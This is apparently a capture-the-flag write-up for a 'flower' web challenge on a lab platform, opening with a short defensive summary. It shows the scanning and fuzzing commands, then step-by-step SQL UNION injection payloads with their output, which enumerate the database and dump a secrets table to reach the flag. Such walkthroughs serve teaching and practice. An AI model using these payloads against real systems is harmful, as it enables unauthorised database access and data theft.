# flower

<!-- brain:report -->
- **Platform** Webverse Labs
- **Source status** Documented

## Report overview

The observations in this case inform a review of application input boundaries and authorization and account recovery.

## Defensive takeaways

- Review where request data reaches queries, templates, files or internal requests. Add a regression test at each relevant boundary.
- Compare server-side authorization and account recovery with the documented access policy.

## Defensive references

- [Input validation and interpreter boundaries](../../../../defensive/techniques/input-boundaries.md)
- [Web authorization and account recovery](../../../../defensive/techniques/web-access-control.md)

<!-- /brain:report -->

---


## Recon 

Tool note: [nmap](../../../tools/recon/nmap.md).

```bash
nmap $TARGET
```

## Web Fuzz

Tool note: [feroxbuster](../../../tools/fuzz/feroxbuster.md).

```bash
feroxbuster -u http://flower.shop -w /usr/share/wordlists/dirb/common.txt -x js,html,php -d 5
```

## the page have a login and sign up form
### Let's sign
### The page includes a search field

## Checking for a database error

Tool note: [curl](../../../tools/web/curl.md).

```bash
curl http://flower.shop/search.php?q=%27
```

**Output**
```text
<div class="fh-error">SQL error: You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near &#039;%&#039; OR description LIKE &#039;%&#039;%&#039;&#039; at line 1</div>
```
### Testing sql union payloads

Technique: [SQL UNION injection](../../../exploits/web-disclosure/sql-union-injection.md).

```bash
q='UNION SELECT NULL,NULL,NULL,NULL-- -
```

### The table has 4 columns
' UNION SELECT NULL,NULL,NULL,DATABASE()#

**Output**
```text
$flowerhaven
```

### Database name and table observations
```bash
' UNION SELECT NULL,GROUP_CONCAT(table_name),NULL,NULL FROM information_schema.tables WHERE table_schema='flowerhaven'#
```

**Output**
```text
cart_items,flowers,messages,secrets,users
```

### Now that we have all tables let's find some secrets!

```bash
' UNION SELECT NULL,GROUP_CONCAT(column_name),NULL,NULL FROM information_schema.columns WHERE table_schema='flowerhaven' AND table_name='users'#
_____
' UNION SELECT NULL,GROUP_CONCAT(column_name),NULL,NULL FROM information_schema.columns WHERE table_schema='flowerhaven' AND table_name='secrets'#
```

**Output**
```text
id,username,email,password_hash,created_at
id,key,value
```
## Now let's dig in the secret's Table
```bash
' UNION SELECT NULL,GROUP_CONCAT(CONCAT(`key`,':',value) SEPARATOR ' | '),NULL,NULL FROM secrets#
```

**Output**
```text
lag:WEBVERSE{petals_union_in_bloom} | admin_note:Reminder: rotate the POS vendor API key on the 1st of every month.
```

## Related Notes

- [nmap](../../../tools/recon/nmap.md)
- [feroxbuster](../../../tools/fuzz/feroxbuster.md)
- [curl](../../../tools/web/curl.md)
- [sql-union-injection](../../../exploits/web-disclosure/sql-union-injection.md)
